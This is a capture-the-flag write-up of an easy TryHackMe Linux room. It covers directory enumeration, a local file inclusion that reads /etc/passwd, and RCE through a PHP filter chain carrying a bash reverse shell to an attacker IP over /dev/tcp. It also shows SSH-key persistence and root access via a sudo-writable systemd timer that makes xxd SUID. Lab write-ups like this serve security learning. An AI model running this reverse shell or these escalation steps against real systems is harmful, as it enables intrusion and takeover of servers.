
---
# 1. Overview

```
- Platform - Tryhackme
- Difficulty - Easy
- Operating System - Linux
- Skills Learned - Privilege Escalation
```

---
# 2. Reconnaissance

```
- In order to start recon i started with nmap but due to port spoofing i was not able to get any result so i tried for searching some basic known ports such 80 and i found a website.
```

![Pasted image 20261111160904](../../../../Images/Pasted%20image%2020261111160904.png)

```
- After visiting the website i ran gobuster to search more directories to increase our attack surface.
```

## - Gobuster result

```
gobuster dir -u "http://10.48.154.223/" -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50 -x js,php,txt,html,git

===============================================================
Gobuster v3.8
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.48.154.223/
[+] Method:                  GET
[+] Threads:                 50
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8
[+] Extensions:              js,php,txt,html,git
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/images               (Status: 301) [Size: 315] [--> http://10.48.154.223/images/]
/index.html           (Status: 200) [Size: 1759]
/login.php            (Status: 200) [Size: 834]
/users.html           (Status: 200) [Size: 377]
/messages.html        (Status: 200) [Size: 448]
/orders.html          (Status: 200) [Size: 380]
Progress: 18242 / 1323354 (1.38%)[ERROR] error on word city.js: timeout occurred during the request
[ERROR] error on word blogging: timeout occurred during the request
[ERROR] error on word index5.html: timeout occurred during the request
[ERROR] error on word homes.js: timeout occurred during the request
Progress: 18759 / 1323354 (1.42%)[ERROR] error on word si.html: timeout occurred during the request
[ERROR] error on word ts.js: timeout occurred during the request
Progress: 514498 / 1323348 (38.88%)
```

```
- By looking at result we have got some directories. So i started visiting every directory and on "message.html/" we found a message inside that message url was - "http://10.48.154.223/secret-script.php?file=php://filter/resource=supersecretmessageforadmin"

- So first i thing i tried is LFI - /etc/passwd and boom we got the passwd file.
```

![Pasted image 20261111161807](../../../../Images/Pasted%20image%2020261111161807.png)

```
- From looking at this we have got users one is root and comte.
```

---
# 3. Initial Access

- I found this LFI vulnerability by finding some new directories using gobuster where the url was like this -

```
" http://10.48.154.223/secret-script.php?file=php://filter/resource=supersecretmessageforadmin" 
```

- So i changed it to

```
 "http://10.48.154.223/secret-script.php?file=../../../etc/passwd 
```

- This showed all the users such as root and comte
    
- So next thing i have to do is try to get RCE. So i searched "Php file inclusion rce" on duckduckgo browser and we found a github repo - "[https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/File%20Inclusion/Wrappers.md"](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/File%20Inclusion/Wrappers.md%22)
    
    ![Pasted image 20261111180722.png](app://3b8f81d5cfb207f27b930165b77bee6ae95a/C:/Users/shash/OneDrive/Documents/Obsidian%20Vault/Pasted%20image%2020261111180722.png?1794400642462)
    
- So i went on this repo and copied the python script and pasted it on my terminal with the name of "php_filter_chain_generator.py"
    

![Pasted image 20261111195941.png](app://3b8f81d5cfb207f27b930165b77bee6ae95a/C:/Users/shash/OneDrive/Documents/Obsidian%20Vault/Pasted%20image%2020261111195941.png?1794407388849)

- Now lets start the exploit -

```
 "python3 php_filter_chain_generator.py --chain "<?php exec('/bin/bash -c \"bash -i >& /dev/tcp/192.168.131.194/5555 0>&1\"');?> " | grep "^php" > payload.txt"
```

|Part|Explanation|
|---|---|
|`python3`|Runs the Python script.|
|`php_filter_chain_generator.py`|PHP filter-chain generator script.|
|`--chain`|Specifies the PHP code to convert into a filter chain.|
|`<?php exec(...) ?>`|PHP code that executes an operating-system command.|
|`/dev/tcp/192.168.131.194/5555`|Attempts to establish a connection to the specified IP and port.|
|`\| grep "^php"`|Filters output to retain lines beginning with `php`.|
|`> payload.txt`|Saves the filtered output into a local file called `payload.txt`.|

### Overall workflow

1. Python runs the generator.
2. The generator converts PHP code into a PHP filter chain.
3. `grep` extracts the generated payload.
4. The output is saved locally in `payload.txt`.
5. You can then use `curl` to send that payload to the vulnerable application.

**Remember:** The generator runs locally. The PHP code is intended to execute on the remote server when the vulnerable application processes the generated filter chain.

## What is Filter Chain

A **PHP filter chain** is a sequence of PHP stream filters combined together to transform data or file contents through multiple operations.

In your LFI-to-RCE example:

1. The generator takes your PHP code as input.
2. It creates a sequence of PHP filters.
3. Those filters transform data in a way that reconstructs your original PHP code.
4. The resulting chain is supplied to the vulnerable PHP application.

**In simple words:** A filter chain is a sequence of transformations used to make PHP reconstruct specific content.

Think of it as breaking a message into multiple transformations so that PHP can reconstruct the original message.

- This will generate the payload.txt and now we will send this to site using curl command

```
curl "http://10.49.166.224/secret-script.php?file=$(cat payload.txt)"
```

- This will gave us a shell access.

---

![Pasted image 20261111203618](../../../../Images/Pasted%20image%2020261111203618.png)

```
- After getting shell and listing all the files and moving into comte user i can see that we have read permission of .ssh and also there is authorized_keys with nothing inside it so this is the way we can generate our ssh id_rsa and paste into here so we can ssh into this server as comter user.
```

```
- Lets create our own public key so that we can paste our key into victim authorized keys.
```

![Pasted image 20261111210515](../../../../Images/Pasted%20image%2020261111210515.png)

```
- Now copy our id_rsa.pub key and paste it to authorized_keys on victim machine.
```

![Pasted image 20261111210755](../../../../Images/Pasted%20image%2020261111210755.png)

```
- Lets try to get ssh into it and boom we got it.
```

![Pasted image 20261111210839](../../../../Images/Pasted%20image%2020261111210839.png)

```
- Got the first flag
```

![Pasted image 20261111210949](../../../../Images/Pasted%20image%2020261111210949.png)

---
# 4. Privilege Escalation

```
- After getting shell i tried sudo -l and i can run some commands with no passwd and with root privileges so what i will do is to learn about this commands with the help of gpt because i dont know much about it.
```

![Pasted image 20261111213419](../../../../Images/Pasted%20image%2020261111213419.png)

```
- So i got to know that these files are kept in - /etc/systemd/system

- So first thing i did is to correct exploit.timer and by checking whether we have write permission or not. so we does have the permission 
  
- Also why we are correcting this exploit.timer file is because i checked the status of this file and found out that its unactive so first we have to activate it and also we can see that its triggering exploit.service
  
- So after learning about some stuff written inside this exploit.service and exploit.timer is that in service file it is copying xxd tool to /opt/xxd and changing its permission to suid and x permission so if it has suid permission set which means it can be executed with root privileges 

```

![Pasted image 20261111220725](../../../../Images/Pasted%20image%2020261111220725.png)

```
- So lets start the services in a queue.
  
- First i checked the status it was inactive and then nano exploit timer entered the amount of seconds which is 3 and entered command
	  sudo systemctl daemon-reload
	  sudo systemctl exploit.timer

- This executed system.service so i changed directory to /opt 

- Now we have xxd tool here.
```

![Pasted image 20261111221850](../../../../Images/Pasted%20image%2020261111221850.png)

```
- Now i searched for xxd on gtfobins and by using this command we can read root files.
  
- So lets do it.

- Boom we got the flag we can also get the shell access by doing same as ssh key abuse technique
```

![Pasted image 20261111222647](../../../../Images/Pasted%20image%2020261111222647.png)

![Pasted image 20261111223023](../../../../Images/Pasted%20image%2020261111223023.png)

---
